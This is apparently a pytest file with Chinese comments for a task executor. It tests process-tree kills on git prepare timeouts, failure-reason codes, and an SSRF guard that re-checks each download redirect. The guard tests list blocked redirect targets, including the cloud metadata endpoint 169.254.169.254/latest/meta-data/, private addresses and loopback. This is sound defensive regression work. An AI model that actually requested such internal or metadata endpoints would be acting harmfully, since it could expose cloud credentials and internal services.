    ``_refine_failure_reason`` 的既有分类不变。

    用一个假 ``git``（PATH 前置的 shell 脚本）模拟「git 会 spawn 孙进程」：
    python 侧的 launcher execvpe 到它，脚本再起 sleep 并 wait。
    """
    from routers import execute as execute_module

    fake_bin = tmp_path / 'bin'
    fake_bin.mkdir()
    pidfile = tmp_path / 'git-grandchild.pid'
    fake_git = fake_bin / 'git'
    fake_git.write_text(f'#!/bin/sh\nsleep 60 & echo $! > {pidfile}\nwait\n')
    fake_git.chmod(0o755)
    monkeypatch.setenv('PATH', f'{fake_bin}{os.pathsep}{os.environ.get("PATH", "")}')

    cmd = ['git', 'clone', '--bare', 'https://example.com/org/repo.git', str(tmp_path / 'cache')]

    # R13：超时 1.0s 太紧——本用例要先经 launcher（python 解释器）execvpe 到假
    # git，再由 sh 起孙进程并**写 pidfile**。实测该冷启动链在本机高负载下
    # 可达 3.0s（10 次采样：0.02/0.03/0.03/0.39/0.41/0.42/1.07/2.13/3.04/3.04s），
    # 于是 1.0s 时约 2/10~3/10 概率在 pidfile 落盘前就超时（`FileNotFoundError`；
    # 同一 flake 在 R12 pristine 基线上同样复现 3/10，与本次改动无关）。
    # 放宽到 8.0s 只改变「等多久才杀」，不改变被验证的语义（组杀 + 文案 + 分类）。
    with pytest.raises(subprocess.TimeoutExpired) as excinfo:
        execute_module._run_prepare_cmd(cmd, {'RLIMIT_NOFILE': (256, 256)}, timeout=8.0)

    # ① 树杀（**先断**，还原修复时红在这条上）：假 git 起的孙进程必须死
    assert _wait_for_file(pidfile), '假 git 没有写出孙进程 pidfile（launcher 链没跑起来）'
    grandchild = int(pidfile.read_text().strip())
    assert _wait_for_pid_dead(grandchild), (
        f'孙进程 pid={grandchild} 在 prepare 超时后仍然活着（孤儿进程未被组杀）'
    )

    # ② 文案：cmd 还原成真实命令（launcher 的 argv 是内部实现细节，绝不外泄）
    assert excinfo.value.cmd == cmd
    assert 'task_launcher' not in str(excinfo.value)
    # ③ 分类：与改动前同一判据（git…clone → git_fetch_failed）
    assert execute_module._refine_failure_reason(str(excinfo.value)) == 'git_fetch_failed'


# ---------------------------------------------------------------------------
# Round6-P2-B（八域审计第 6 轮 · executor 段）：302 复检必须透传
# EXECUTOR_ALLOW_PRIVATE_NETWORK
#
# 缺陷：重定向复检只调 _host_is_restricted，不看开关；而 node 每一跳重入
# downloadFile → assertSafeHttpUrl 都读同一个全局开关
# （lib/ssrf-guard.ts：`const allow = options.allowPrivateNetwork === true ||
# config.allowPrivateNetwork === true; if (allow) return;`）。后果：内网拓扑里
# 「同主机 302 到另一个内网地址」在 node 成功、在 python 必然失败。
#
# 放行边界（**R62 起按 ADR-032 改为契约口径**；此前是「开关开启 ⇒ 放行一切非
# loopback 的受限地址」，那会让 169.254.169.254（云元数据）在开关态可达）：
#   * 开关关闭 → 私网/回环/link-local 全拒；
#   * 开关开启 → **只放行 privateIPv4**（契约 networkPolicy.switch.semantics）；
#     link-local（含云元数据）/cgnat/unspecified/multicast/reserved 一律仍拒，
#     与 admin `assertSafeExecutorUrl`、node `categoryAllowed` 同构；
#   * 开关开启 → loopback **仍拒绝**（本仓 SEC-NEW-2 ADR 的 git-face 收紧，
#     node 会放行——这是两端唯一刻意保留的差异，首跳与复检必须同判）；
#   * 恒拒表（契约 metadataAddresses）**先于开关**：任何姿态任何开关都 DENY。
# ---------------------------------------------------------------------------


def _patch_redirect_transport(monkeypatch, handler):
    import httpx as _httpx

    from routers import execute as execute_module

    class PatchedClient(_httpx.AsyncClient):
        def __init__(self, *a, **k):
            k['transport'] = _httpx.MockTransport(handler)
            super().__init__(*a, **k)

    monkeypatch.setattr(execute_module.httpx, 'AsyncClient', PatchedClient)


def _redirect_handler(target: str, seen: list):
    import httpx as _httpx

    def handler(request: _httpx.Request) -> _httpx.Response:
        # R85：下载面把 host 换成**已校验 IP** 建连（钉扎）⇒ 原主机名在 `Host` 头里，
        # `request.url.host` 是可读的 IP。断言按 Host 头写（虚拟主机语义未变）。
        host = request.headers.get('host') or request.url.host
        seen.append(host)
        if host == 'admin.example':
            return _httpx.Response(302, headers={'Location': target})
        return _httpx.Response(200, content=b'private-bytes')

    return handler


def test_package_redirect_to_private_rejected_when_switch_off(tmp_path, monkeypatch):
    """回归（默认姿态）：开关关闭时 302→内网必须拒绝——修复前行为逐字不变。"""
    from routers import execute as execute_module

    monkeypatch.setattr(execute_module.settings, 'allow_private_network', False)
    _patch_public_dns(monkeypatch)   # R85：下载面钉扎需要可解析的主机名
    seen: list = []
    _patch_redirect_transport(monkeypatch, _redirect_handler('http://10.0.0.5/secret', seen))
    dest = tmp_path / '.package.zip'

    with pytest.raises(RuntimeError, match='受限网络'):
        asyncio.run(execute_module._download_package(
            'http://admin.example/packages/p.zip', dest))
    # 只打到首跳：内网地址绝不曾被请求
    assert seen == ['admin.example']
    assert not dest.exists()


def test_package_redirect_to_private_allowed_when_switch_on(tmp_path, monkeypatch):
    """Round6-P2-B 主体：开关开启时 302→内网放行（与 node 同场景成功）。

    反证：改动前复检只看 _host_is_restricted → 这里必抛「受限网络」，用例红。
    """
    from routers import execute as execute_module

    monkeypatch.setattr(execute_module.settings, 'allow_private_network', True)
    _patch_public_dns(monkeypatch)   # R85：下载面钉扎需要可解析的主机名
    seen: list = []
    _patch_redirect_transport(monkeypatch, _redirect_handler('http://10.0.0.5/secret', seen))
    dest = tmp_path / '.package.zip'

    size = asyncio.run(execute_module._download_package(
        'http://admin.example/packages/p.zip', dest))
    assert size == len(b'private-bytes')
    assert seen == ['admin.example', '10.0.0.5']


@pytest.mark.parametrize('allow', [True, False], ids=['switch-on', 'switch-off'])
def test_package_redirect_to_metadata_rejected_in_both_switch_states(
        allow, tmp_path, monkeypatch):
    """169.254.169.254 是云元数据（linkLocal）：**任何开关状态都拒绝**。

    R62（ADR-032 落地）：本条此前**反向**钉住「跟随成功」——理由是与 node 的
    `if (allow) return;` 同判。该裁定已由 ADR-032 推翻：契约
    `networkPolicy.switch.semantics` 只放行 `privateIPv4`，而
    `addresses.linkLocal.description` 明写 169.254.0.0/16 **含云元数据**；
    admin `assertSafeExecutorUrl` 与 node `categoryAllowed`（gitRepo 面）都拒。
    ⇒ python 的复检也不再跟随，且**只打到首跳**（元数据地址绝不被请求）。
    """
    from routers import execute as execute_module

    monkeypatch.setattr(execute_module.settings, 'allow_private_network', allow)
    _patch_public_dns(monkeypatch)   # R85：下载面钉扎需要可解析的主机名
    seen: list = []
    _patch_redirect_transport(
        monkeypatch, _redirect_handler('http://169.254.169.254/latest/meta-data/', seen))
    dest = tmp_path / '.package.zip'

    with pytest.raises(RuntimeError, match='受限网络'):
        asyncio.run(execute_module._download_package(
            'http://admin.example/packages/p.zip', dest))
    assert seen == ['admin.example'], (
        f'allow_private_network={allow} 时元数据地址被请求了：{seen}')
    assert not dest.exists()


def test_package_redirect_to_loopback_rejected_even_with_switch_on(tmp_path, monkeypatch):
    """loopback 裁定不随开关放行（SEC-NEW-2 ADR，node 在此处会放行）。

    首跳闸对 127.0.0.1 的裁定已如此（_assert_safe_package_url），复检必须同判——
    否则「首跳拒、302 放」又是一种跨跳不一致。
    """
    from routers import execute as execute_module

    monkeypatch.setattr(execute_module.settings, 'allow_private_network', True)
    for i, target in enumerate([
        'http://127.0.0.1:8500/metadata',
        'http://[::1]:8500/metadata',
        'http://localhost:8500/metadata',
    ]):
        seen: list = []
        _patch_redirect_transport(monkeypatch, _redirect_handler(target, seen))
        with pytest.raises(RuntimeError, match='受限网络'):
            asyncio.run(execute_module._download_package(
                'http://admin.example/packages/p.zip', tmp_path / f'.package-lo-{i}.zip'))


def _called_names(func) -> set:
    """函数体里**真正被调用**的名字集合（AST，不受注释/字符串影响）。"""
    import ast
    import inspect
    import textwrap

    tree = ast.parse(textwrap.dedent(inspect.getsource(func)))
    names = set()
    for node in ast.walk(tree):
        if isinstance(node, ast.Call):
            target = node.func
            if isinstance(target, ast.Name):
                names.add(target.id)
            elif isinstance(target, ast.Attribute):
                names.add(target.attr)
    return names


def test_package_redirect_recheck_uses_the_shared_verdict():
    """结构性钉住：逐跳复检调的是**共享判据**，不是裸的 _host_is_restricted。

    这正是本缺陷的根因形态——两处各写一份判定，改一处忘另一处即分叉。
    用 AST 取真实调用名（注释里提到 ``_package_url_host_denied`` 不算数），
    还原修复（复检退回裸 ``_host_is_restricted``）时本用例红。
    """
    from routers import execute as execute_module

    called = _called_names(execute_module._download_package)
    assert '_package_url_host_denied' in called, (
        '重定向复检必须走 _package_url_host_denied（与首跳闸同一判据）'
    )
    assert '_host_is_restricted' not in called, (
        '重定向复检不得再裸调 _host_is_restricted——那会忽略 '
        'EXECUTOR_ALLOW_PRIVATE_NETWORK，重新引入与 node 的分叉'
    )


@pytest.mark.parametrize('host', [
    '10.0.0.5',            # RFC1918
    '192.168.1.10',        # RFC1918
    '169.254.169.254',     # 云元数据（link-local）
    '127.0.0.1',           # loopback
    '93.184.216.34',       # 公网
])
def test_package_redirect_gate_matches_first_hop_gate(host, monkeypatch):
    """结构性钉住：首跳闸与逐跳复检**同源**（同一判据，逐档同判）。

    任何一方漂移（例如 _assert_safe_package_url 改回自己写一份判定）都会在这里
    变红。
    """
    from routers import execute as execute_module

    for allow in (False, True):
        monkeypatch.setattr(execute_module.settings, 'allow_private_network', allow)
        denied = execute_module._package_url_host_denied(host)
        try:
            execute_module._assert_safe_package_url(f'http://{host}/p.zip')
            first_hop_denied = False
        except HTTPException:
            first_hop_denied = True
        assert denied == first_hop_denied, (host, allow)


# 「具体取值」断言**独立成用例**（R70）：此前它写在上面那个 parametrize 函数体内
# ⇒ 一条失败会被报 5 次（每个 host 参数各报一遍），噪音掩盖真因。现在它是自己的
# parametrize 表：一条失败只报一条，且失败行自带 host 语义。
GATE_VALUE_CASES = [
    ('93.184.216.34', False, '公网恒放行'),
    ('10.0.0.5', False, 'RFC1918 私网随开关放行'),
    ('169.254.169.254', True, '云元数据（linkLocal）在任何开关状态都拒'),
    ('127.0.0.1', True, 'loopback 恒拒（不随开关放行）'),
]


@pytest.mark.parametrize('host,expected_denied,why', GATE_VALUE_CASES,
                         ids=[case[2] for case in GATE_VALUE_CASES])
def test_package_redirect_gate_specific_values(host, expected_denied, why, monkeypatch):
    """闸门的**具体取值**（ADR-032 契约口径）：公网恒放行；私网随开关；
    loopback 与云元数据（linkLocal）在**任何**开关状态都拒。

    `why` 只进用例 id（失败行自带语义），不参与断言。
    """
    from routers import execute as execute_module

    monkeypatch.setattr(execute_module.settings, 'allow_private_network', True)
    assert execute_module._package_url_host_denied(host) is expected_denied, (
        f'{host} 的闸门结论应为 denied={expected_denied}（{why}）'
    )


# ---------------------------------------------------------------------------
# R12 · task-48：prepare 超时的**结构化归因码**（此前零守卫）
#
# 变异反证（R12 变异普查，整套 pytest 全绿）：把 `_run_prepare_cmd` 超时分支里
# `_StructuredPrepareTimeout(cmd, timeout, 'git_fetch_failed', _hint)` 的第三个
# 参数换成 `'package_fetch_failed'`，无一例转红。
#
# 为什么既有用例拦不住：`test_git_prepare_timeout_keeps_both_classification_paths`
# 是**手工构造** `_StructuredPrepareTimeout(..., 'git_fetch_failed', ...)` 再断言
# 它自己的属性——那是在测构造函数，不是在测**生产代码传了什么码**。
# `test_prepare_timeout_via_launcher_kills_tree_and_keeps_real_cmd` 走的是真实
# 生产路径，但只用 `_refine_failure_reason(str(exc))`（文本二次猜测）断言——
# 文本里带 `git clone timed out`，与结构化码是否漂移**无关**。于是「结构化码」
# 这条出口完全没有守卫：改错了，回调仍按文本猜回 git_fetch_failed，测试照绿，
# 而任何**直接用 `exc.failure_reason`** 的消费方（回调构造点优先采用它）归因漂移。
#
# 这就是「两路出口同码」这条设计承诺最容易被破坏的地方：只守其中一路，
# 另一路漂移了也没人发现。
# ---------------------------------------------------------------------------

@pytest.mark.skipif(sys.platform == 'win32', reason='POSIX 进程组/整树杀语义')
def test_prepare_timeout_structured_reason_is_git_fetch_failed(tmp_path, monkeypatch):
    """真实超时路径产出的**结构化码**必须是 git_fetch_failed（不是文本猜出来的）。"""
    from routers import execute as execute_module

    # 绝不能让本用例跑到真 git 上（cwd 是仓库内的 executor-python，`git fetch`
    # 会真连远端、且结果随环境变化——首次写这条时就在 scratch 树里以 128 失败）。
    # 与同文件既有用例同款：PATH 前置一个只会睡死的假 git。
    fake_bin = tmp_path / 'bin'
    fake_bin.mkdir()
    fake_git = fake_bin / 'git'
    fake_git.write_text('#!/bin/sh\nsleep 60\n')
    fake_git.chmod(0o755)
    monkeypatch.setenv('PATH', f'{fake_bin}{os.pathsep}{os.environ.get("PATH", "")}')

    # cmd 里带 git 动词：`_run_prepare_cmd` 用「cmd 里有没有 clone/fetch/checkout」
    # 决定是否附上生成物可识别的 `git <verb> timed out` 骨架。用 git 形态的 argv
    # （而不是 `sh -c sleep`）才能同时驱动**两路**出口——本用例的判据正是
    # 「两路同码」，cmd 不具 git 形态时第二路本来就无话可说。
    cmd = ['git', 'fetch', 'origin']

    with pytest.raises(subprocess.TimeoutExpired) as excinfo:
        execute_module._run_prepare_cmd(cmd, None, timeout=0.5)

    # ① 结构化码（回调构造点优先采用的正是这个属性）
    assert excinfo.value.failure_reason == 'git_fetch_failed', (
        f'prepare 超时的结构化码漂移为 {excinfo.value.failure_reason!r}；'
        '回调会据此归因，改错后 git 超时被报成包拉取失败')

    # ② 两路出口必须同码（这条是设计承诺本身，不是附带断言）
    assert execute_module._refine_failure_reason(str(excinfo.value)) == (
        excinfo.value.failure_reason), (
        '结构化码与文本二次猜测给出了不同归因——两路出口已分叉')


def test_build_cancel_terminal_payload_classifies_by_request():
    """停机取消的终态载荷按「是否 admin 主动 kill」分流 killed / executor_restart。

    变异反证（R12）：把 `'failureReason': 'killed' if failed_by_request else
    'executor_restart'` 里的 `'killed'` 改成别的分类码，整套 pytest 全绿——
    `_build_cancel_terminal_payload` **没有任何直接用例**（既有 killed 断言走的
    是 `_push_killed_callback` 另一条路径，停机断言走的是
    `fail_prepare_stage_executions_on_shutdown`）。这条函数只在
    「执行/产物上传阶段被取消」时被调用，正是最少被跑到的那条路径。

    归因错了的后果不是崩溃，而是中台把「用户点了终止」记成「执行器停机」，
    或反过来——两者的运维处置完全不同（前者无需干预，后者要查执行器）。
    """
    from routers import execute as execute_module
    from routers.execute import ExecuteRequest, _LiveExecution

    req = ExecuteRequest(
        executionId='exec-cancel-payload',
        task={'name': 'noop', 'runtime': 'python'},
    )

    # ① admin 主动 kill → killed
    killed_entry = _LiveExecution('exec-cancel-payload')
    killed_entry.killed_by_request = True
    payload = execute_module._build_cancel_terminal_payload(req, killed_entry)
    assert payload['failureReason'] == 'killed'
    assert payload['status'] == 'failed'
    assert payload['executionId'] == 'exec-cancel-payload'

    # ② 执行器自身停机（未收到 kill）→ executor_restart
    shutdown_entry = _LiveExecution('exec-cancel-payload')
    payload = execute_module._build_cancel_terminal_payload(req, shutdown_entry)
    assert payload['failureReason'] == 'executor_restart'

    # ③ 两个分支的文案必须不同（同码不同文会让中台按文本二次猜测时分叉）
    assert execute_module._build_cancel_terminal_payload(
        req, killed_entry)['errorMessage'] != execute_module._build_cancel_terminal_payload(
        req, shutdown_entry)['errorMessage']
